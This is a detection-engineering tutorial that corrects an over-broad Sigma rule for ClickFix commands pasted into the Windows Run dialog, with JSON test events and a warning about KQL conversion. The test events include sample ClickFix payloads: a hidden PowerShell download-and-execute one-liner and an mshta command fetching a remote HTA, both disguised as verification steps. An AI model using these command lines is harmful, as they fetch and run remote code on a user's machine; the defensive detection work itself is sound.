ClickFix pages trick a user into pasting a command into the Run dialog, and Windows records it under the `RunMRU` key. Microsoft's [ClickFix analysis](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/) describes those entries, and its [hunting query](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml) notes that entries such as `mshta\1` are benign. This community rule fires on far more than ClickFix.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="9-21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU\'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: 1 of selection_*
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

Typing `cmd` fires it, and so do an intranet link and an installer that writes outside `RunMRU`. You'd disable it within a week, real detections included. Before reading on, try to fix the rule so both ClickFix events match and the four benign events don't. Read the condition, then decide which combination of selections describes a pasted payload.

## Fixing the condition

`1 of selection_*` lets any selection match alone, when you want all three: a `RunMRU` entry that starts an interpreter and fetches from the web.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10,21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
falsepositives:
  - Users pasting a URL into a command they typed themselves
level: high
```
```json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

> [!WARNING] Trailing backslashes in registry paths
> The fix also drops the trailing backslash after `RunMRU`. Put it back on line 10 and select the KQL target. With pysigma-backend-kusto 1.0.1 and `microsoft_xdr`, the clause becomes `RegistryKey endswith "\\Explorer\\RunMRU*"` with a literal asterisk, which matches nothing. The test events still pass because they run against the Sigma rule. SigmaHQ's [ClickFix registry rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) has the same problem, so read the converted query for every target you deploy.

> [!FIELD] SigmaHQ, 2024
> SigmaHQ's `RunMRU` rules by Ahmed Farouk and Nasreddine Bencherchali come as a pair. The `high` [rule in `rules/`](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml) needs PowerShell plus a suspicious keyword, and the `low` [rule in `rules-threat-hunting/`](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml) keeps every entry for hunters. When a rule matches too much, split it into an alert and a hunt.

## References

- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [SigmaHQ release packages (Releases.md)](https://github.com/SigmaHQ/sigma/blob/master/Releases.md)
- [SigmaHQ release workflow](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/release.yml)
- [Packaging script: tests/sigma-package-release.py](https://github.com/SigmaHQ/sigma/blob/master/tests/sigma-package-release.py)
- [Introducing Sigma rule packages and releases](https://medium.com/sigma-hq/introducing-sigma-rule-packages-releases-76043ce42e81)
- [Sigma rules specification: status and level](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md)
- [Sigma filters specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-filters-specification.md)
- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [pySigma processing conditions](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/conditions/rule.py)
- [SigmaHQ: Psexec Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_sysinternals_psexec_execution.yml)
- [CISA AA23-193A: Enhanced monitoring to detect APT activity targeting Outlook Online](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-193a)
- [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules)
- [Chainsaw](https://github.com/WithSecureLabs/chainsaw)
- [The DFIR Report: Sigma rules](https://github.com/The-DFIR-Report/Sigma-Rules)
- [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules)
- [detections.ai: About](https://detections.ai/about)
- [detections.ai: Plans](https://detections.ai/pricing)
- [mikecybersec: Detecting ClickFixing with detections.ai](https://mikecybersec.medium.com/detecting-clickfixing-with-detections-ai-community-sourced-detections-ecc774adabf9)
- [SOC Prime: Community subscription](https://help.socprime.com/en/articles/6258420-community)
- [Uncoder IO](https://github.com/UncoderIO/Uncoder_IO)
- [Elastic detection-rules](https://github.com/elastic/detection-rules)
- [Elastic License 2.0 (detection-rules)](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt)
- [Splunk security_content](https://github.com/splunk/security_content)
- [Azure-Sentinel](https://github.com/Azure/Azure-Sentinel)
- [Microsoft-365-Defender-Hunting-Queries (deprecated)](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries)
- [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License)
- [SigmaHQ yamllint configuration](https://github.com/SigmaHQ/sigma/blob/master/.yamllint)
- [yamllint: key-duplicates](https://yamllint.readthedocs.io/en/stable/rules.html#module-yamllint.rules.key_duplicates)
- [Azure-Sentinel: CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml)
- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
- [Microsoft: Think before you ClickFix](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
- [Azure-Sentinel: ClickFix and FileFix execution correlated with RunMRU](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml)
- [SigmaHQ: Potential ClickFix Execution Pattern - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml)
- [SigmaHQ: Command Executed Via Run Dialog Box - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml)
- [SigmaHQ: Potentially Suspicious Command Executed Via Run Dialog Box](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml)
- [Nextron Systems: How to Write Sigma Rules](https://www.nextron-systems.com/2018/02/10/write-sigma-rules/)
- [SigmaHQ: known false positives on baseline logs](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/known-FPs.csv)
- [SigmaHQ rule conventions](https://github.com/SigmaHQ/sigma-specification/blob/main/sigmahq/sigmahq-rule-convention.md)
- [SigmaHQ deprecated rules summary](https://github.com/SigmaHQ/sigma/blob/master/deprecated/deprecated.csv)
- [SigmaHQ promotion script](https://github.com/SigmaHQ/sigma/blob/master/tests/promote_rules_status.py)
- [SigmaHQ regression tests](https://github.com/SigmaHQ/sigma/blob/master/regression_data/README.md)
- [sigma-cli](https://github.com/SigmaHQ/sigma-cli)
- [NCC Group: Detecting Rclone](https://www.nccgroup.com/research/detecting-rclone-an-effective-tool-for-exfiltration/)
- [SigmaHQ: PUA - Rclone Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_pua_rclone_execution.yml)
- [Detection Engineering Maturity Matrix (Kyle Bailey)](https://github.com/k-bailey/detection-engineering-maturity-matrix)
- [Splunk attack_data](https://github.com/splunk/attack_data)
- [Elastic: Rolling your own Detections as Code with Elastic Security](https://www.elastic.co/blog/detections-as-code-elastic-security)
- [Elastic Security Labs: Detections as Code timeline and new features](https://www.elastic.co/security-labs/detection-as-code-timeline-and-new-features)
